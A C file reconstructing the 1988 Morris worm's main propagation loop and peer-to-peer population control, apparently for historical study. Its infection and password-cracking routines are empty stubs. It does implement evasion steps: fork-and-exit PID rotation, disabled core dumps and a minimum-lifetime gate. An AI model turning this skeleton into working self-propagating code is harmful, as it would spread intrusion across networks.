/*
 * MORRIS WORM - CORE PROPAGATION MECHANICS
 *
 * Faithful distillation of the 1988 Morris worm mainloop and coexistence
 * mechanism, based on the decompiled source (arialdomartini/morris-worm)
 * and Seely's 1989 "A Tour of the Worm."
 *
 * Three core ideas:
 *
 *   1. Host-finding + infection (hg / hi / hl / ha)
 *      Four enumeration strategies, each of which both discovers hosts AND
 *      attempts infection via the exploit vectors internally. They are NOT
 *      just exploit functions — they are target-finders that carry exploits.
 *        hg — netstat gateway scan
 *        hi — trust-file hosts (/etc/hosts.equiv, /.rhosts, ~/.forward)
 *        hl — random probe of local subnet
 *        ha — random probe of remote/gateway subnet
 *      The actual exploit mechanisms (fingerd buffer overflow, sendmail DEBUG
 *      injection, rsh via cracked credentials or .rhosts trust) are invoked
 *      from inside these functions against each discovered host.
 *
 *   2. Population control — checkother(), TCP port 23357
 *      Two-layer coexistence mechanism:
 *        Layer 1 (the 1-in-7 bug): at the top of checkother(), 1-in-7 worms
 *          roll random() % 7 == 0 and return immediately without participating
 *          in population control at all. These worms never set pleasequit and
 *          run forever — "immortal" instances.
 *        Layer 2 (dice roll): worms that do participate connect to a peer on
 *          port 23357, exchange a magic-number handshake, then each generates
 *          a random number. XOR of their low bits: if result == 1 the server
 *          wins, otherwise the client wins. The loser sets pleasequit.
 *      NOTE: port 11357 was used by report_breakin() as a beacon to
 *      128.32.137.13 — a separate mechanism, and one that was broken in the
 *      original due to a socket/UDP mismatch bug.
 *
 *   3. Process renewal — fork/exit inside the main loop
 *      Each iteration: fork(), parent exits, child continues. This rotates the
 *      process ID each cycle specifically to defeat ps-based detection.
 *
 * cracksome() runs each cycle (four-state password machine). It is stubbed
 * here — it is integral to the loop structure but not to propagation logic.
 * Its progress counter (nextw) gates the pleasequit exit: even after losing
 * the population control dice roll, the worm will not exit until nextw > 0,
 * giving it a minimum operational lifetime of ~15 minutes.
 *
 * Sources:
 *   - arialdomartini/morris-worm (decompiled source, worm.c + cracksome.c)
 *   - Donn Seely, "A Tour of the Worm," 1989
 *     https://www.cs.unc.edu/~jeffay/courses/nidsS05/attacks/seely-RTMworm-89.html
 */

#define _DEFAULT_SOURCE
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/socket.h>
#include <sys/time.h>
#include <sys/resource.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <fcntl.h>
#include <errno.h>
#include <time.h>
#include <signal.h>

/* pleasequit: set by the losing side of the population control dice roll.
 * The worm checks this at the bottom of each main loop iteration but will
 * not exit until nextw > 0 (at least one password-cracking pass completed). */
static int pleasequit = 0;

/* nextw: index into the password dictionary — tracks cracking progress.
 * Gates the pleasequit exit so the worm lives long enough to be useful. */
static int nextw = 0;

/* ============================================================================
 * HOST-FINDING + INFECTION STUBS  (hg / hi / hl / ha)
 * ============================================================================
 * Each function both enumerates targets AND attempts infection against them.
 * Returns 0 on failure (no hosts found or all infection attempts failed),
 * non-zero on success. The exploit vectors — fingerd overflow, sendmail DEBUG,
 * rsh via cracked credentials, rsh via .rhosts trust — are called from inside
 * these functions; they are not exposed at the mainloop level.
 */

static int hg(void) {
    /* Gateway targeting: runs netstat, parses output, prioritises gateways.
     * Gateways are high-value: compromising one reaches multiple subnets. */
    return 0;
}

static int hi(void) {
    /* Trust-file hosts: scans /etc/hosts.equiv, /.rhosts, and each user's
     * ~/.forward for hostnames. These hosts are pre-trusted, making rsh
     * exploitation trivial without needing cracked credentials. */
    return 0;
}

static int hl(void) {
    /* Local subnet probe: takes the local host's address, masks off the host
     * part, substitutes a random value, and attempts infection. */
    return 0;
}

static int ha(void) {
    /* Remote subnet probe: same as hl() but operates on subnets reachable
     * through known gateways, giving the worm inter-subnet reach. */
    return 0;
}

/* ============================================================================
 * PASSWORD CRACKING STUB  (cracksome)
 * ============================================================================
 * Four-state machine dispatching strat_0 / strat_1 / try_words / dict_words.
 * Called once per main loop iteration. Its side effect — incrementing nextw —
 * is what gates the pleasequit exit condition.
 */

static void cracksome(void) {
    /* State machine: 0=trivial, 1=username variants, 2=embedded dict,
     * 3=/usr/dict/words. Each call advances one word; cmode increments when
     * a strategy is exhausted. nextw tracks overall progress. */
    nextw++;  /* stub: simulate cracking progress so pleasequit gate works */
}

/* ============================================================================
 * POPULATION CONTROL  (checkother, TCP port 23357)
 * ============================================================================
 */

static void checkother(void) {
    int sock, flags, r;
    struct sockaddr_in addr;
    long my_rand, peer_rand;

    /* LAYER 1 — the 1-in-7 bug.
     * One in seven worms skips population control entirely and never sets
     * pleasequit. These instances run forever regardless of how many copies
     * already occupy the host. This is the root cause of the cascade: once
     * an immortal copy exists on a machine, it keeps forking and infecting
     * indefinitely, and each infected host may itself spawn immortal copies. */
    if ((random() % 7) == 0)
        return;

    /* LAYER 2 — connect to peer worm on port 23357. */
    sock = socket(AF_INET, SOCK_STREAM, 0);
    if (sock < 0) return;

    memset(&addr, 0, sizeof(addr));
    addr.sin_family      = AF_INET;
    addr.sin_port        = htons(23357);
    addr.sin_addr.s_addr = htonl(INADDR_LOOPBACK);

    flags = fcntl(sock, F_GETFL, 0);
    fcntl(sock, F_SETFL, flags | O_NONBLOCK);

    r = connect(sock, (struct sockaddr *)&addr, sizeof(addr));

    if (r != 0 && !(r < 0 && errno == EINPROGRESS)) {
        /* No peer present — we are alone on this host, no action needed. */
        close(sock);
        return;
    }

    /* Peer worm found. Exchange magic-number handshake, then dice roll:
     * each side generates a random number; XOR of their low bits decides
     * the winner. Loser sets pleasequit. The worm still won't exit until
     * nextw > 0 (see bottom of mainloop). */
    my_rand = random();
    if (recv(sock, &peer_rand, sizeof(peer_rand), 0) == sizeof(peer_rand)) {
        send(sock, &my_rand, sizeof(my_rand), 0);
        if (((my_rand ^ peer_rand) & 1) == 1) {
            /* Peer wins the XOR roll — we are the loser. */
            pleasequit = 1;
        }
    }
    close(sock);
}

/* ============================================================================
 * SUPPORTING STUBS
 * ============================================================================ */

static void other_sleep(int seconds) {
    /* In the real worm: sleeps while periodically running the population
     * control server so the listening queue does not overflow. */
    if (seconds > 0)
        sleep((unsigned)seconds);
}

static void h_clean(void) {
    /* Called after 12 hours of runtime. Clears the accumulated host table so
     * the worm re-discovers targets fresh rather than cycling stale entries. */
}

/* ============================================================================
 * MAIN PROPAGATION LOOP
 * ============================================================================
 * This is mainloop() from worm.c, reproduced structurally verbatim.
 *
 * Pre-loop: one immediate infection attempt using the three most reliable
 * vectors (hg, hl, ha) before entering the cycle.
 *
 * Each cycle:
 *   1. cracksome()        — advance password cracking state machine one step
 *   2. fork/exit          — rotate process ID to defeat ps-based detection
 *   3. hg/hi/ha/hl        — find and infect hosts (conditional: try next only
 *                           if previous returned 0)
 *   4. other_sleep(120)   — 2-minute window during which this instance also
 *                           acts as a population-control server on port 23357
 *   5. h_clean()          — after 12 hours, reset host table
 *   6. pleasequit check   — exit only if we lost the dice roll AND have made
 *                           at least one cracking pass (nextw > 0)
 */

static void mainloop(void) {
    long time0, time1;
    time(&time0);

    /* Pre-loop: immediate infection attempt before the cycle begins.
     * Note the different vector combination vs. the loop body. */
    if (hg() == 0 && hl() == 0)
        ha();

    checkother();
    cracksome();
    other_sleep(30);

    while (1) {
        cracksome();

        /* Fork and let the parent exit: child continues with a fresh PID. */
        if (fork() > 0)
            exit(0);

        /* Infection attempt: try each host-finding strategy in order,
         * falling through to the next only if the previous found nothing. */
        if (hg() == 0 && hi() == 0 && ha() == 0)
            hl();

        /* 2-minute sleep during which this worm also serves as the
         * population-control peer on port 23357 for incoming worms. */
        other_sleep(120);

        time(&time1);
        if (time1 - time0 >= 60 * 60 * 12)
            h_clean();

        /* Exit only if: (a) we lost the population control dice roll, AND
         * (b) password cracking has made at least one pass (nextw > 0).
         * This ensures a minimum operational lifetime before yielding. */
        if (pleasequit && nextw > 0)
            exit(0);
    }
}

/* ============================================================================
 * ENTRY POINT
 * ============================================================================ */

int main(void) {
    struct rlimit rl = { 0, 0 };

    /* Disable core dumps — avoid leaving forensic artifacts. */
    setrlimit(RLIMIT_CORE, &rl);

    signal(SIGPIPE, SIG_IGN);

    srandom((unsigned)time(NULL) ^ (unsigned)getpid());

    mainloop();
    return 0;
}
